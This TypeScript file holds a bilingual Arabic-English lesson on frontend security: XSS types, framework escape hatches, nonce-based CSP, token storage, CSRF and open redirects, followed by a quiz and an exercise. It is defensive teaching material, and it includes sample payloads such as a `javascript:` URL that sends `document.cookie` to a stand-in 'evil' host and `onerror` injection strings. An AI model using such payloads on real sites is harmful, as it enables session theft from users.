import { t, p, ul, code, diagram, table, tip, info, warn, mistake, best, sec } from '../../../helpers';
import type { Lesson } from '../../../types';

const lesson: Lesson = {
  id: 'fe-arch-security',
  title: t('أمان الـ Frontend: XSS و CSP و تخزين التوكن', 'Frontend Security: XSS, CSP and Token Storage'),
  summary: t(
    'التهديدات اللي بتخص الـ frontend: أنواع XSS وإزاي الـ frameworks بتحميك وإمتى لأ، Content Security Policy، CSRF و cookies، تخزين التوكن، clickjacking، و supply-chain.',
    'Frontend-specific threats: XSS types and how frameworks protect you (and when they do not), Content Security Policy, CSRF and cookies, token storage, clickjacking, and supply chain.',
  ),
  difficulty: 'advanced',
  minutes: 22,
  group: t('الجودة والأمان', 'Quality and Security'),
  prerequisites: ['fe-arch-api-layer'],
  objectives: [
    t('تفهم stored و reflected و DOM-based XSS', 'Understand stored, reflected and DOM-based XSS'),
    t('تعرف الـ "escape hatches" اللي بتلغي حماية React/Angular', 'Know the escape hatches that bypass React/Angular protection'),
    t('تكتب CSP مبنية على nonce', 'Write a nonce-based CSP'),
    t('تختار مكان آمن للتوكن وتحمي من CSRF', 'Choose a safe token storage and defend against CSRF'),
  ],
  sections: [
    sec('xss', t('الـ XSS: أخطر تهديد في الـ frontend', 'XSS: the top frontend threat'), [
      p(
        "الـ XSS (Cross-Site Scripting) إن المهاجم ينجح يشغّل JavaScript بتاعه **جوه موقعك**. ساعتها يقدر يعمل أي حاجة المستخدم يقدر يعملها: يقرا البيانات، يبعت requests باسمه، يسرق توكن من localStorage، أو يغيّر الصفحة لـ login مزيف. الكود ده بيشتغل بنفس الـ origin فـ CORS والـ same-origin policy مش بيحموا.",
        "XSS (Cross-Site Scripting) means an attacker manages to run their JavaScript **inside your site**. They can then do anything the user can: read data, send requests as them, steal a token from localStorage, or swap the page for a fake login. The code runs on your origin, so CORS and the same-origin policy do not help.",
      ),
      table(
        [t('النوع', 'Type'), t('مصدر الـ payload', 'Payload source'), t('مثال', 'Example')],
        ['Stored', t('متخزن في الـ DB', 'Stored in the DB'), t('تعليق فيه `<img src=x onerror=...>`', 'A comment containing `<img src=x onerror=...>`')],
        ['Reflected', t('في الـ URL وبيرجع في الـ response', 'In the URL, echoed in the response'), '`/search?q=<script>…`'],
        ['DOM-based', t('الـ JS بتاعك بياخده من URL/storage ويحطه في الـ DOM', 'Your JS reads URL/storage and writes it to the DOM'), '`el.innerHTML = location.hash.slice(1)`'],
      ),
      diagram(`
        sequenceDiagram
          participant A as Attacker
          participant S as Server
          participant V as Victim browser
          A->>S: Post comment with script payload
          V->>S: Open product page
          S-->>V: HTML includes payload
          V->>V: Payload runs on shop.com origin
          V->>A: Sends session data or acts as victim
      `),
    ]),
    sec('frameworks', t('الـ frameworks بتحميك... إلا لو', 'Frameworks protect you... unless'), [
      p(
        "React و Angular و Vue بيعملوا escape للنص تلقائيًا: `{comment}` بيتعرض كنص حتى لو فيه `<script>`. المشكلة بتيجي من الـ **escape hatches**:",
        "React, Angular and Vue escape text automatically: `{comment}` renders as text even if it contains `<script>`. Trouble comes from the **escape hatches**:",
      ),
      code('tsx', `
        // 1. raw HTML
        <div dangerouslySetInnerHTML={{ __html: comment.body }} />          // React
        // <div [innerHTML]="comment.body"></div>                             // Angular sanitizes, but bypassSecurityTrustHtml() does not

        // 2. URLs: javascript: scheme
        <a href={user.website}>Website</a>      // user.website = "javascript:fetch('//evil/?c='+document.cookie)"

        // 3. direct DOM APIs
        ref.current.innerHTML = searchParam;
        eval(userInput); new Function(userInput); setTimeout(userInput);
      `, {
        notes: [
          [2, 'لو لازم HTML (rich text)، اعمله sanitize بـ DOMPurify الأول.', 'If you must render HTML (rich text), sanitize with DOMPurify first.'],
          [6, 'React 19 بيعمل block لـ `javascript:` URLs، بس validate الـ protocol بنفسك برضه.', 'React 19 blocks `javascript:` URLs, but validate the protocol yourself anyway.'],
          [9, 'APIs زي `innerHTML` و `eval` ممنوعة مع أي input.', 'APIs like `innerHTML` and `eval` are off-limits with any input.'],
        ],
      }),
      code('typescript', `
        import DOMPurify from 'dompurify';

        export const safeHtml = (dirty: string) =>
          DOMPurify.sanitize(dirty, { ALLOWED_TAGS: ['b', 'i', 'a', 'p', 'ul', 'li', 'br'], ALLOWED_ATTR: ['href'] });

        export const safeUrl = (url: string) => {
          try {
            const u = new URL(url, location.origin);
            return ['http:', 'https:', 'mailto:'].includes(u.protocol) ? u.href : '#';
          } catch { return '#'; }
        };
      `, {
        notes: [
          [4, 'allowlist صريحة أأمن من blocklist.', 'An explicit allowlist is safer than a blocklist.'],
          [9, 'اسمح بـ protocols معروفة بس.', 'Allow only known protocols.'],
        ],
      }),
    ]),
    sec('csp', t('الـ Content Security Policy', 'Content Security Policy'), [
      p(
        "الـ CSP هي خط الدفاع التاني: header بيقول للمتصفح \"شغّل scripts من المصادر دي بس\". حتى لو المهاجم حقن `<script>`، المتصفح هيرفض يشغله لأنه مالوش الـ nonce الصح.",
        "CSP is the second line of defense: a header telling the browser \"only run scripts from these sources\". Even if an attacker injects `<script>`, the browser refuses because it lacks the right nonce.",
      ),
      code('http', `
        Content-Security-Policy:
          default-src 'self';
          script-src 'nonce-r4nd0m123' 'strict-dynamic';
          style-src 'self' 'nonce-r4nd0m123';
          img-src 'self' data: https://cdn.shop.com;
          connect-src 'self' https://api.shop.com;
          object-src 'none';
          base-uri 'none';
          frame-ancestors 'none';
          report-to csp-endpoint;
      `, {
        notes: [
          [3, 'nonce عشوائي جديد لكل response — بس الـ scripts اللي معاها نفس الـ nonce تشتغل.', 'A fresh random nonce per response — only scripts carrying it run.'],
          [3, '`strict-dynamic` بيسمح للـ scripts الموثوقة تحمّل chunks تانية (مهم للـ code splitting).', '`strict-dynamic` lets trusted scripts load further chunks (important for code splitting).'],
          [9, '`frame-ancestors none` بيمنع الـ clickjacking (موقعك ما يتحطش في iframe).', '`frame-ancestors none` prevents clickjacking (your site cannot be framed).'],
        ],
      }),
      tip(
        "ابدأ بـ `Content-Security-Policy-Report-Only` لمدة أسبوع، جمّع الـ reports، صلّح المخالفات، وبعدين فعّلها. Next.js و Angular SSR بيدعموا الـ nonces.",
        "Start with `Content-Security-Policy-Report-Only` for a week, collect reports, fix violations, then enforce. Next.js and Angular SSR support nonces.",
      ),
      warn(
        "`'unsafe-inline'` في `script-src` بيلغي تقريبًا كل فايدة الـ CSP ضد XSS.",
        "`'unsafe-inline'` in `script-src` cancels almost all of CSP's XSS protection.",
      ),
      info(
        "Trusted Types (`require-trusted-types-for 'script'`) بتخلي المتصفح يرفض أي `innerHTML = string` عادي — لازم يعدي على policy بتعمل sanitize. Angular بيدعمها built-in.",
        "Trusted Types (`require-trusted-types-for 'script'`) makes the browser reject plain `innerHTML = string` — values must pass through a sanitizing policy. Angular supports it built-in.",
      ),
    ]),
    sec('tokens', t('تخزين التوكن و CSRF', 'Token storage and CSRF'), [
      table(
        [t('المكان', 'Location'), t('XSS يقدر يسرقه؟', 'XSS can steal it?'), 'CSRF', t('ملاحظات', 'Notes')],
        ['localStorage', t('أيوه', 'Yes'), t('مش معرض', 'Not exposed'), t('سهل بس خطر مع XSS', 'Easy but risky with XSS')],
        [t('Memory (variable)', 'Memory (variable)'), t('صعب (بس يقدر يستخدمه)', 'Harder (can still use it)'), t('مش معرض', 'Not exposed'), t('بيروح مع الـ refresh', 'Lost on refresh')],
        [t('HttpOnly cookie', 'HttpOnly cookie'), t('لأ', 'No'), t('معرض → SameSite + CSRF token', 'Exposed → SameSite + CSRF token'), t('الأفضل غالبًا', 'Usually best')],
      ),
      code('http', `
        Set-Cookie: session=abc123; HttpOnly; Secure; SameSite=Lax; Path=/; Max-Age=3600
      `, {
        notes: [[1, '`HttpOnly` = الـ JS مش شايفه، `Secure` = HTTPS بس، `SameSite=Lax` = مش بيتبعت مع POST من مواقع تانية.', '`HttpOnly` = invisible to JS, `Secure` = HTTPS only, `SameSite=Lax` = not sent on cross-site POSTs.']],
      }),
      p(
        "الـ pattern الشائع: access token قصير في الـ memory + refresh token في HttpOnly cookie، أو BFF (Backend-for-Frontend) بيمسك التوكنات خالص والمتصفح معاه session cookie بس. التفاصيل في [[security]].",
        "A common pattern: a short-lived access token in memory + a refresh token in an HttpOnly cookie, or a BFF (Backend-for-Frontend) holding all tokens while the browser keeps only a session cookie. Details in [[security]].",
      ),
      mistake(
        "الاعتقاد إن HttpOnly cookie بيحميك من XSS. هو بيمنع **سرقة** التوكن، بس الـ script المحقون لسه يقدر يبعت requests باسم المستخدم من نفس الصفحة. منع XSS نفسه هو الأساس.",
        "Believing an HttpOnly cookie protects you from XSS. It prevents **stealing** the token, but an injected script can still send requests as the user from the page. Preventing XSS itself is the foundation.",
      ),
    ]),
    sec('more', t('تهديدات تانية', 'Other threats'), [
      ul(
        ["**Supply chain**: كل npm package بيشتغل بصلاحياتك. `npm audit`، lockfile، Dependabot/Renovate، وقلّل الـ dependencies.", "**Supply chain**: every npm package runs with your privileges. `npm audit`, a lockfile, Dependabot/Renovate, and fewer dependencies."],
        ["**Third-party scripts من CDN**: استخدم Subresource Integrity `integrity=\"sha384-...\"`.", "**Third-party CDN scripts**: use Subresource Integrity `integrity=\"sha384-...\"`."],
        ["**Secrets في الـ bundle**: أي env var بيوصل للـ client (`NEXT_PUBLIC_`، `VITE_`) عام. مفيش API keys سرية في الفرونت أبدًا.", "**Secrets in the bundle**: any env var shipped to the client (`NEXT_PUBLIC_`, `VITE_`) is public. Never put secret API keys in the frontend."],
        ["**Open redirects**: `?returnUrl=https://evil.com` — اقبل paths داخلية بس.", "**Open redirects**: `?returnUrl=https://evil.com` — accept internal paths only."],
        ["**`postMessage`**: اتأكد من `event.origin` دايمًا.", "**`postMessage`**: always verify `event.origin`."],
      ),
      best(
        "Defense in depth: escape تلقائي من الـ framework + sanitize للـ HTML + CSP بـ nonce + HttpOnly cookies + validation على السيرفر. ومتعتمدش على validation الـ frontend للأمان أبدًا — المهاجم بيكلم الـ API مباشرة.",
        "Defense in depth: framework auto-escaping + HTML sanitization + nonce CSP + HttpOnly cookies + server-side validation. Never rely on frontend validation for security — attackers call the API directly.",
      ),
    ]),
  ],
  quiz: [
    {
      q: t('أنهي سطر عرضة لـ XSS في React؟', 'Which line is XSS-prone in React?'),
      options: ['`<div dangerouslySetInnerHTML={{ __html: input }} />`', '`<div>{input}</div>`', '`<input value={input} />`'],
      answer: 0,
      explanation: t('الاتنين التانيين بيعملوا escape تلقائي.', 'The other two are auto-escaped.'),
      difficulty: 'beginner',
    },
    {
      q: t('إيه فايدة الـ nonce في الـ CSP؟', 'What is the nonce for in CSP?'),
      options: [t('يسمح بس للـ scripts اللي السيرفر حطها', 'Allows only scripts the server placed'), t('يشفّر الـ scripts', 'Encrypts scripts'), t('يسرّع التحميل', 'Speeds up loading')],
      answer: 0,
      explanation: t('المهاجم مش عارف الـ nonce العشوائي.', 'The attacker cannot know the random nonce.'),
      difficulty: 'intermediate',
    },
    {
      q: t('`VITE_STRIPE_SECRET_KEY` في الفرونت. المشكلة؟', '`VITE_STRIPE_SECRET_KEY` in the frontend. The problem?'),
      options: [t('أي حد يقدر يقراه من الـ bundle', 'Anyone can read it from the bundle'), t('مفيش مشكلة', 'No problem'), t('Vite مش بيقرا env vars', 'Vite does not read env vars')],
      answer: 0,
      explanation: t('أي حاجة بتوصل للمتصفح عامة.', 'Anything shipped to the browser is public.'),
      difficulty: 'beginner',
    },
  ],
  exercises: [
    {
      title: t('عرض تعليقات rich text بأمان', 'Render rich-text comments safely'),
      difficulty: 'advanced',
      requirements: [
        t('التعليقات فيها HTML بسيط (bold، links)', 'Comments contain simple HTML (bold, links)'),
        t('اعرضها من غير XSS، والـ links تفتح في tab جديدة بأمان', 'Render without XSS, opening links safely in a new tab'),
      ],
      solution: {
        lang: 'tsx',
        code: `import DOMPurify from 'dompurify';

DOMPurify.addHook('afterSanitizeAttributes', node => {
  if (node.tagName === 'A') {
    const href = node.getAttribute('href') ?? '';
    if (!/^https?:\\/\\//i.test(href)) node.removeAttribute('href');
    node.setAttribute('target', '_blank');
    node.setAttribute('rel', 'noopener noreferrer nofollow');
  }
});

export function Comment({ html }: { html: string }) {
  const clean = useMemo(
    () => DOMPurify.sanitize(html, { ALLOWED_TAGS: ['b', 'strong', 'i', 'em', 'a', 'p', 'br'], ALLOWED_ATTR: ['href'] }),
    [html],
  );
  return <div className="comment" dangerouslySetInnerHTML={{ __html: clean }} />;
}`,
      },
      explanation: t(
        'allowlist للـ tags والـ attributes، الـ hook بيشيل أي href مش http(s) وبيضيف `noopener` عشان الصفحة الجديدة ما تتحكمش في `window.opener`. والأحسن كمان تعمل sanitize على السيرفر وقت الحفظ.',
        'An allowlist of tags and attributes; the hook strips non-http(s) hrefs and adds `noopener` so the new page cannot control `window.opener`. Ideally also sanitize on the server at save time.',
      ),
    },
  ],
  interview: [
    {
      q: t('React بيحميني من XSS؟', 'Does React protect me from XSS?'),
      a: t(
        "بيعمل escape للنص في JSX، فده بيغطي أغلب الحالات. بس مش بيحمي من `dangerouslySetInnerHTML` من غير sanitize، URLs بـ `javascript:` (React 19 بيمنعها بس validate برضه)، الوصول المباشر للـ DOM بـ refs، `eval`، ومكتبات third-party. ولازم CSP كطبقة تانية.",
        "It escapes text in JSX, covering most cases. It does not protect against unsanitized `dangerouslySetInnerHTML`, `javascript:` URLs (React 19 blocks them, but validate anyway), direct DOM access via refs, `eval`, or third-party libraries. CSP is needed as a second layer.",
      ),
      level: 'mid',
      kind: 'concept',
    },
    {
      q: t('تخزّن الـ JWT فين؟', 'Where do you store the JWT?'),
      a: t(
        "الأفضل HttpOnly + Secure + SameSite cookie (أو BFF) عشان XSS ما يقدرش يسرقه، مع حماية CSRF. لو لازم bearer token: access token قصير في الـ memory و refresh token في HttpOnly cookie. localStorage آخر اختيار.",
        "Preferably an HttpOnly + Secure + SameSite cookie (or a BFF) so XSS cannot steal it, with CSRF protection. If a bearer token is required: a short-lived access token in memory and the refresh token in an HttpOnly cookie. localStorage is the last resort.",
      ),
      level: 'mid',
      kind: 'scenario',
    },
  ],
  related: ['fe-arch-api-layer', 'fe-arch-testing-strategies', 'security', 'http'],
  realWorld: [
    t('ثغرات XSS في widgets تعليقات وmarkdown renderers من أشهر الـ bug bounties.', 'XSS in comment widgets and markdown renderers is among the most common bug bounties.'),
    t('GitHub و Google بيستخدموا CSP صارمة مبنية على nonce.', 'GitHub and Google use strict nonce-based CSPs.'),
  ],
};

export default lesson;
